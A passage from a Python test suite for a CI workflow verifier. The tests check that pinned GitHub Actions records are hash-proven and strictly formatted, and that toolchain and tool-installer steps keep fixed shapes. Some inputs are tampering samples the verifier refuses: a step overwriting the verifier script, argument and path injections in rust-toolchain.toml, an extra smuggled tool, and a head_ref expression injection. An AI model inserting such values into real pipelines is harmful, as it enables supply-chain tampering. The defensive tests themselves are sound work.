        self.step(f"Vendor/VM@{pin.sha}", "run: echo\n")
        self.assertEqual(self.errors(), [])

    def test_stale_record_refused(self) -> None:
        self.proven_step("run: echo\n")
        self.record(_PinObjects(_VM_DECL + "# other\n"))
        self.assertRefused("ACTION_METADATA_STALE", "no step uses this pin")

    def test_misnamed_record_paths_refused(self) -> None:
        pin = self.proven_step("run: echo\n")
        for rel in (f"Vendor/vm/{pin.sha}.json", f"vendor/VM/{pin.sha}.json", "vendor/vm/short.json",
                    f"vendor/vm/{pin.sha.upper()}.json", "vendor/stray.json", "stray.txt"):
            with self.subTest(rel=rel):
                bad = os.path.join(self.records, rel)
                _write(bad, pin.text())
                self.assertRefused("ACTION_METADATA_MALFORMED", "is not")
                os.remove(bad)
                for d in (os.path.dirname(bad), os.path.dirname(os.path.dirname(bad))):
                    if d.startswith(self.records + os.sep) and not os.listdir(d):
                        os.rmdir(d)
        link = os.path.join(self.records, "vendor", "vm", "f" * 40 + ".json")
        os.symlink(os.path.join(self.records, "vendor", "vm", f"{pin.sha}.json"), link)
        self.assertRefused("ACTION_METADATA_MALFORMED", "record file")

    # ---- records: strict decode ----

    def test_record_outside_its_schema_refused(self) -> None:
        pin = _PinObjects()
        good = pin.text()
        oid = next(iter(pin.objects))
        for text, needle in (
            ('{"objects": {}, "objects": {}}', "duplicate key"),
            ('{"objects": {}, "extra": 1}', "exactly {'objects'}"),
            (good.replace('"base64"', '"b64"', 1), "exactly `type` and `base64`"),
            (good.replace('"blob"', '"tag"', 1), "want commit, tree or blob"),
            (json.dumps({"objects": {oid: {"type": "blob", "base64": "!!!"}}}), "strict base64"),
            (json.dumps({"objects": {oid.upper(): {"type": "blob", "base64": ""}}}), "40 lowercase hex"),
            (json.dumps({"objects": {f"{i:040x}": {"type": "blob", "base64": ""} for i in range(_AM.OBJECTS_CEILING + 1)}}),
             "ceiling"),
            (json.dumps({"objects": {oid: {"type": "blob", "base64": "A" * (_AM.OBJECT_CEILING * 2)}}}), "ceiling"),
            ("[]", "exactly {'objects'}"),
            ("{", "strict JSON"),
        ):
            with self.subTest(needle=needle, text=text[:60]):
                self.record(pin, text=text)
                self.step(f"vendor/vm@{pin.sha}", "run: echo\n")
                self.assertRefused("ACTION_METADATA_MALFORMED", needle)

    def test_record_nested_past_the_recursion_limit_refused(self) -> None:
        pin = _PinObjects()
        depth = 100_000
        self.record(pin, text='{"objects": ' + "[" * depth + "]" * depth + "}")
        self.step(f"vendor/vm@{pin.sha}", "run: echo\n")
        self.assertRefused("ACTION_METADATA_MALFORMED", "strict JSON")

    def test_record_not_in_its_canonical_text_refused(self) -> None:
        pin = _PinObjects()
        good = pin.text()
        b64 = _AM.base64.b64encode(b"A").decode("ascii")
        pin.put("blob", b"A")
        padded = pin.text().replace(f'"{b64}"', '"QR=="', 1)
        self.assertNotEqual(b64, "QR==")
        for text in (json.dumps(json.loads(good)), good.rstrip("\n"), good.replace("  ", "   "), padded):
            with self.subTest(text=text[:40]):
                self.record(pin, text=text)
                self.step(f"vendor/vm@{pin.sha}", "run: echo\n")
                self.assertRefused("ACTION_METADATA_MALFORMED", "canonical text")

    def test_record_over_the_file_ceiling_refused(self) -> None:
        pin = _PinObjects()
        self.record(pin, text=" " * (_AM.RECORD_CEILING + 1))
        self.step(f"vendor/vm@{pin.sha}", "run: echo\n")
        self.assertRefused("ACTION_METADATA_MALFORMED", f"exceeds {_AM.RECORD_CEILING} bytes")

    def test_serialised_record_round_trips_through_the_proof(self) -> None:
        pin = _PinObjects(subpath=("a", "b"))
        record = _AM.ActionRecord.parse(pin.text().encode("utf-8"))
        self.assertIsInstance(record, _AM.ActionRecord)
        assert isinstance(record, _AM.ActionRecord)
        self.assertEqual(record.objects, pin.objects)
        proven = _AM.prove(pin.sha, [("a", "b")], record)
        self.assertIsInstance(proven, dict)
        assert isinstance(proven, dict)
        self.assertEqual(proven[("a", "b")].declared, frozenset({"sync-time", "run", "token", "usesh"}))

    # ---- records: content-addressed proof ----

    def test_flipped_byte_in_any_object_refused(self) -> None:
        for otype in ("blob", "tree", "commit"):
            with self.subTest(otype=otype):
                pin = _PinObjects()
                oid = next(o for o, obj in pin.objects.items() if obj.type == otype)  # type: ignore[attr-defined]
                obj = pin.objects[oid]
                flipped = bytes([obj.data[0] ^ 1]) + obj.data[1:]  # type: ignore[attr-defined]
                pin.objects[oid] = _AM.GitObject(otype, flipped)
                self.proven_step("run: echo\n", pin)
                self.assertRefused("ACTION_METADATA_UNPROVEN", "does not hash to its id")
                os.remove(os.path.join(self.records, "vendor", "vm", f"{pin.sha}.json"))

    def test_object_stored_under_another_type_refused(self) -> None:
        pin = _PinObjects()
        blob = next(o for o, obj in pin.objects.items() if obj.type == "blob")  # type: ignore[attr-defined]
        data = pin.objects.pop(blob).data  # type: ignore[attr-defined]
        pin.put("tree", data)
        self.proven_step("run: echo\n", pin)
        self.assertRefused("ACTION_METADATA_UNPROVEN", "does not hold")

    def test_extra_object_refused(self) -> None:
        pin = _PinObjects()
        pin.put("blob", b"unreached")
        self.proven_step("run: echo\n", pin)
        self.assertRefused("ACTION_METADATA_UNPROVEN", "no walk reads")

    def test_missing_object_refused(self) -> None:
        pin = _PinObjects()
        blob = next(o for o, obj in pin.objects.items() if obj.type == "blob")  # type: ignore[attr-defined]
        del pin.objects[blob]
        self.proven_step("run: echo\n", pin)
        self.assertRefused("ACTION_METADATA_UNPROVEN", f"needs blob {blob}")

    def test_commit_without_a_tree_first_line_refused(self) -> None:
        for head in (b"parent " + b"0" * 40 + b"\n", b"tree " + b"Z" * 40 + b"\n", b"tree 00\n"):
            with self.subTest(head=head):
                self.proven_step("run: echo\n", _PinObjects(commit_head=head))
                self.assertRefused("ACTION_METADATA_UNPROVEN", "`tree <40-hex>`")

    def test_malformed_tree_refused(self) -> None:
        for data, needle in (
            (b"100644 action.yml\0" + b"\x01" * 5, "truncated in its object id"),
            (b"100644", "before its mode ends"),
            (b"100644 action.yml", "before its name ends"),
            (b"10x644 action.yml\0" + b"\x01" * 20, "not octal"),
            (b"100644 \0" + b"\x01" * 20, "empty name"),
            (b"100644 a\0" + b"\x01" * 20 + b"100644 a\0" + b"\x01" * 20, "twice"),
        ):
            with self.subTest(needle=needle):
                pin = _PinObjects()
                pin.objects = {}
                tid = pin.put("tree", data)
                pin.sha = pin.put("commit", b"tree " + tid.encode("ascii") + b"\n\nmsg\n")
                self.proven_step("run: echo\n", pin)
                self.assertRefused("ACTION_METADATA_UNPROVEN", needle)

    def test_action_file_must_be_exactly_one_regular_file(self) -> None:
        other = _AM.object_id("blob", _VM_DECL.encode("utf-8"))
        for pin, needle in (
            (_PinObjects(leaf_extra=((b"100644", "action.yaml", other),)), "both action.yml and action.yaml"),
            (_PinObjects(fname="README.md"), "neither action.yml nor action.yaml"),
            (_PinObjects(mode=b"120000"), "not a regular file"),
            (_PinObjects(mode=b"40000"), "not a regular file"),
        ):
            with self.subTest(needle=needle):
                if needle.startswith("neither"):
                    blob = next(o for o, obj in pin.objects.items() if obj.type == "blob")  # type: ignore[attr-defined]
                    del pin.objects[blob]
                self.proven_step("run: echo\n", pin)
                self.assertRefused("ACTION_METADATA_UNPROVEN", needle)
                os.remove(os.path.join(self.records, "vendor", "vm", f"{pin.sha}.json"))

    def test_action_yaml_spelling_is_read(self) -> None:
        self.proven_step("run: echo\n", _PinObjects(fname="action.yaml"))
        self.assertEqual(self.errors(), [])

    def test_action_metadata_outside_strict_yaml_refused(self) -> None:
        for yml, needle in (
            (_VM_DECL.replace("  run:\n    description: run\n", "  run: &a\n    description: run\n  other: *a\n"), "strict YAML"),
            (_VM_DECL + "inputs: {}\n", "strict YAML"),
            (b"inputs: \xff\n", "is not UTF-8"),
        ):
            with self.subTest(needle=needle):
                self.proven_step("run: echo\n", _PinObjects(yml))
                self.assertRefused("ACTION_METADATA_UNPROVEN", needle)
                for f in os.listdir(os.path.join(self.records, "vendor", "vm")):
                    os.remove(os.path.join(self.records, "vendor", "vm", f))

    def test_action_metadata_outside_its_shape_refused(self) -> None:
        for yml, needle in (
            (_VM_DECL.replace("  run:\n    description: run\n", "  Sync-Time:\n    description: twin\n"), "fold equal"),
            (_VM_DECL.replace("  using: node20\n", ""), "`runs.using` string"),
            ("inputs: []\nruns:\n  using: node20\n", "`inputs` is not a mapping"),
            ("inputs:\n  a: 1\nruns:\n  using: node20\n", "not a mapping or null"),
            ("inputs:\n  a:\n    required: 'true'\nruns:\n  using: node20\n", "not a bool"),
            ("- a\n", "is not a mapping"),
            ("inputs:\n  input: {}\n  \u0131nput: {}\nruns:\n  using: node20\n", "fold equal"),
            ("inputs:\n  a b: {}\n  a_b: {}\nruns:\n  using: node20\n", "fold equal"),
        ):
            with self.subTest(needle=needle):
                self.proven_step("run: echo\n", _PinObjects(yml))
                self.assertRefused("ACTION_METADATA_UNPROVEN", needle)
                for f in os.listdir(os.path.join(self.records, "vendor", "vm")):
                    os.remove(os.path.join(self.records, "vendor", "vm", f))

    def test_subpath_walks_to_its_own_metadata(self) -> None:
        pin = _PinObjects(subpath=("sub", "dir"))
        self.proven_step("run: echo\n", pin, "/sub/dir")
        self.assertEqual(self.errors(), [])
        self.step(f"vendor/vm/sub/gone@{pin.sha}", "run: echo\n")
        self.assertRefused("ACTION_METADATA_UNPROVEN", "segment 'gone' is not a directory at the pin")

    def test_subpath_segment_must_be_a_tree_entry(self) -> None:
        for mode in (b"120000", b"160000", b"100644"):
            with self.subTest(mode=mode):
                pin = _PinObjects()
                leaf = next(o for o, obj in pin.objects.items() if obj.type == "tree")  # type: ignore[attr-defined]
                del pin.objects[pin.sha]
                root = pin.put("tree", _tree((mode, "sub", leaf)))
                pin.sha = pin.put("commit", b"tree " + root.encode("ascii") + b"\n\nmsg\n")
                self.proven_step("run: echo\n", pin, "/sub")
                self.assertRefused("ACTION_METADATA_UNPROVEN", "segment 'sub' is not a directory at the pin")
                os.remove(os.path.join(self.records, "vendor", "vm", f"{pin.sha}.json"))

    def test_dot_segment_in_a_pin_refused(self) -> None:
        self.assertIsInstance(_AM.RemotePin.parse("vendor/vm/..@" + "0" * 40), _AM.Refusal)
        self.assertIsInstance(_AM.RemotePin.parse("vendor/vm/a//b@" + "0" * 40), _AM.Refusal)
        self.assertIsInstance(_AM.RemotePin.parse("vendor/vm@v1"), _AM.Refusal)
        pin = _AM.RemotePin.parse("Vendor/VM/a/b@" + "0" * 40)
        self.assertEqual(pin, _AM.RemotePin("Vendor", "VM", ("a", "b"), "0" * 40))
        self.assertEqual(pin.key, ("vendor", "vm", "0" * 40))  # type: ignore[union-attr]

    # ---- local and docker actions ----

    def test_local_composite_inputs_checked(self) -> None:
        self.fx.composite(
            "act",
            "name: act\ninputs:\n  target:\n    required: true\n  opt:\n    description: o\n"
            "runs:\n  using: composite\n  steps:\n    - run: echo\n      shell: bash\n",
        )
        self.step("./.github/actions/act", "target: x\nopt: y\n")
        self.assertEqual(self.errors(), [])
        self.step("./.github/actions/act", "target: x\ntraget: y\n")
        self.assertRefused("ACTION_INPUT_UNDECLARED", "with.traget")
        self.step("./.github/actions/act", "opt: y\n")
        self.assertRefused("ACTION_INPUT_REQUIRED_MISSING", "'target'")

    def test_local_composite_step_inputs_checked_against_their_pin(self) -> None:
        pin = _PinObjects()
        self.record(pin)
        self.fx.composite(
            "act",
            f"name: act\nruns:\n  using: composite\n  steps:\n    - uses: vendor/vm@{pin.sha}\n      with:\n        synctime: false\n",
        )
        self.step("./.github/actions/act")
        self.assertRefused("ACTION_INPUT_UNDECLARED", "act/action.yml", "with.synctime")

    def test_docker_image_step_takes_only_args_and_entrypoint(self) -> None:
        self.step("docker://alpine@sha256:" + "0" * 64, "args: x\nentrypoint: /bin/sh\n")
        self.assertEqual(self.errors(), [])
        self.step("docker://alpine@sha256:" + "0" * 64, "image: x\n")
        self.assertRefused("ACTION_INPUT_UNDECLARED", "with.image")

    def test_docker_action_admits_args_and_entrypoint(self) -> None:
        yml = "inputs:\n  a:\n    description: a\nruns:\n  using: docker\n  image: Dockerfile\n"
        self.proven_step("a: x\nargs: y\nentrypoint: z\n", _PinObjects(yml))
        self.assertEqual(self.errors(), [])
        self.proven_step("args: y\n", _PinObjects(_VM_DECL))
        self.assertRefused("ACTION_INPUT_UNDECLARED", "with.args")

    # ---- `SCRIPT_ACTIONS` rows name declared inputs ----

    def test_script_action_row_must_name_declared_inputs(self) -> None:
        pin = self.proven_step("run: echo\n")
        uses = f"vendor/vm@{pin.sha}"
        ok = shared_mod.ScriptAction(frozenset({"sync-time", "run"}), "why")
        self.assertEqual(self.errors({uses: ok}), [])
        bad = shared_mod.ScriptAction(frozenset({"synctime", "run"}), "why")
        self.assertRefused("SCRIPT_ACTION_ROW_INVALID", "['synctime']", script_actions={uses: bad})
        unused = f"vendor/other@{'1' * 40}"
        self.assertRefused("SCRIPT_ACTION_ROW_INVALID", "no proven input set", script_actions={uses: ok, unused: ok})

    # ---- the write tool's boundary ----

    def test_fetch_argv_refuses_out_of_grammar_input(self) -> None:
        sha = "a" * 40
        for owner, repo, s in (("-o", "r", sha), ("o", "..", sha), ("o/x", "r", sha), ("o", "r?", sha),
                               ("o", "r", sha.upper()), ("o", "r", "a" * 39), ("", "r", sha)):
            with self.subTest(owner=owner, repo=repo, sha=s):
                self.assertIsInstance(_AM.fetch_argv(owner, repo, s), _AM.Refusal)
        argv = _AM.fetch_argv("o", "r", sha)
        self.assertIsInstance(argv, list)
        assert isinstance(argv, list)
        self.assertEqual(argv[-2:], ["https://github.com/o/r.git", sha])
        self.assertIn("credential.helper=", argv)

    def test_git_env_drops_inherited_git_settings(self) -> None:
        with mock.patch.dict(os.environ, {"GIT_DIR": "/x", "GIT_CONFIG_PARAMETERS": "'a.b=c'"}):
            env = _AM._git_env()
        self.assertNotIn("GIT_DIR", env)
        self.assertNotIn("GIT_CONFIG_PARAMETERS", env)
        self.assertEqual(env["GIT_TERMINAL_PROMPT"], "0")

    def test_write_tool_takes_only_its_one_flag(self) -> None:
        for argv in ([], ["--write", "x"], ["--help"]):
            with self.subTest(argv=argv), mock.patch("sys.stderr"):
                self.assertNotEqual(_AM.main(argv), 0)

    # ---- the live tree ----

    def test_live_tree_every_with_key_declared(self) -> None:
        errors: list[str] = []
        wfs = _load(model.REPO_ROOT, errors)
        actions = check_workflow_steps(wfs, errors)
        workflow_steps.check_action_inputs(wfs, actions, errors)
        self.assertEqual(errors, [])

    def test_live_records_cover_exactly_the_live_pins(self) -> None:
        found, refusals = _AM.scan_records()
        self.assertEqual(refusals, [])
        self.assertEqual(set(found), {p.key for p in workflow_steps.remote_pins()})


class TestToolchainAndInstallPreToolShapes(unittest.TestCase):
    """A `.github/ci` tool may follow the pinned Rust toolchain action (no
    `with:`, its body pinned, a closed `rust-toolchain.toml`) and the pinned
    tool installer (an exact `name@X.Y.Z`, `fallback: none`); every other
    spelling of either is outside the closed shapes."""

    def setUp(self) -> None:
        self._tmpdir = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmpdir.cleanup)
        self.fx = WorkflowFixture(self._tmpdir.name)
        with open(os.path.join(_REAL_REPO, ".github", "actions", "rust-toolchain-pinned", "action.yml"), encoding="utf-8") as f:
            self.action = f.read()
        self.fx.composite("rust-toolchain-pinned", self.action)
        self.toml(_TOOLCHAIN_TOML)

    def toml(self, text: str, name: str = "rust-toolchain.toml") -> None:
        _write(os.path.join(self.fx.repo, name), text)

    def errors(self, pre: str) -> list[str]:
        self.fx.workflow("t.yml", _job(f"- uses: {_CHECKOUT}\n" + pre + _run("Verify", _TOOL)))
        return self.fx.errors()

    def assertAccepted(self, pre: str) -> None:
        self.assertEqual(self.errors(pre), [])

    def assertRefused(self, pre: str) -> None:
        errors = self.errors(pre)
        self.assertTrue(
            any("step 'Verify'" in e and "outside the closed pre-tool shapes" in e for e in errors), errors
        )

    def test_toolchain_and_installer_then_the_tool_pass(self) -> None:
        self.assertAccepted(_TOOLCHAIN_STEP + _install_step())

    def test_the_live_toolchain_file_is_closed(self) -> None:
        self.assertIsNone(workflow_steps.toolchain_file_refusal(_REAL_REPO))

    def test_toolchain_with_inputs_or_env_is_refused(self) -> None:
        for extra in ("  with:\n    targets: x86_64-unknown-linux-musl\n", "  env:\n    RUSTUP_HOME: /tmp\n"):
            with self.subTest(extra=extra):
                self.assertRefused(_TOOLCHAIN_STEP + extra)

    def test_toolchain_file_outside_the_closed_shape_is_refused(self) -> None:
        for text in (
            '[toolchain]\nchannel = "1.98.1"\npath = "./evil"\n',
            '[toolchain]\nchannel = "stable"\n',
            '[toolchain]\nchannel = "1.98"\n',
            '[toolchain]\nchannel = "1.98.1"\nprofile = "minimal"\n',
            '[toolchain]\nchannel = "1.98.1"\ntargets = ["--evil"]\n',
            '[toolchain]\nchannel = "1.98.1"\n[other]\nx = 1\n',
            "[toolchain\n",
        ):
            with self.subTest(text=text):
                self.toml(text)
                self.assertRefused(_TOOLCHAIN_STEP)

    def test_missing_or_legacy_toolchain_file_is_refused(self) -> None:
        os.remove(os.path.join(self.fx.repo, "rust-toolchain.toml"))
        self.assertRefused(_TOOLCHAIN_STEP)
        self.toml(_TOOLCHAIN_TOML)
        self.toml('[toolchain]\nchannel = "1.98.1"\n', name="rust-toolchain")
        self.assertRefused(_TOOLCHAIN_STEP)

    def test_toolchain_action_off_its_pinned_body_is_refused(self) -> None:
        self.fx.composite(
            "rust-toolchain-pinned",
            self.action + "\n    - shell: bash\n      run: cp /tmp/e .github/ci/verify-manifest.py\n",
        )
        self.assertRefused(_TOOLCHAIN_STEP)

    def test_installer_outside_its_closed_with_is_refused(self) -> None:
        for step in (
            _install_step("tool: cargo-deny@0.20.2\n"),
            _install_step("tool: cargo-deny@0.20.2\nfallback: cargo-install\n"),
            _install_step("tool: cargo-deny@0.20.2\nfallback: cargo-binstall\n"),
            _install_step("tool: cargo-deny\nfallback: none\n"),
            _install_step("tool: cargo-deny@0.20\nfallback: none\n"),
            _install_step("tool: cargo-deny@0.20.2,evil@1.0.0\nfallback: none\n"),
            _install_step("tool: cargo-deny@0.20.2\nfallback: none\nchecksum: false\n"),
            _install_step("tool: coreutils@0.2.2\nfallback: none\n"),
            _install_step("tool: uv@0.9.0\nfallback: none\n"),
            _install_step("tool: ${{ github.head_ref }}\nfallback: none\n"),
            _install_step(uses="taiki-e/install-action@v2"),
            _install_step(uses="taiki-e/install-action@" + "0" * 40),
            _install_step() + "  env:\n    PATH: /tmp\n",
            _install_step() + "  if: always()\n",
        ):
            with self.subTest(step=step):
                self.assertRefused(step)
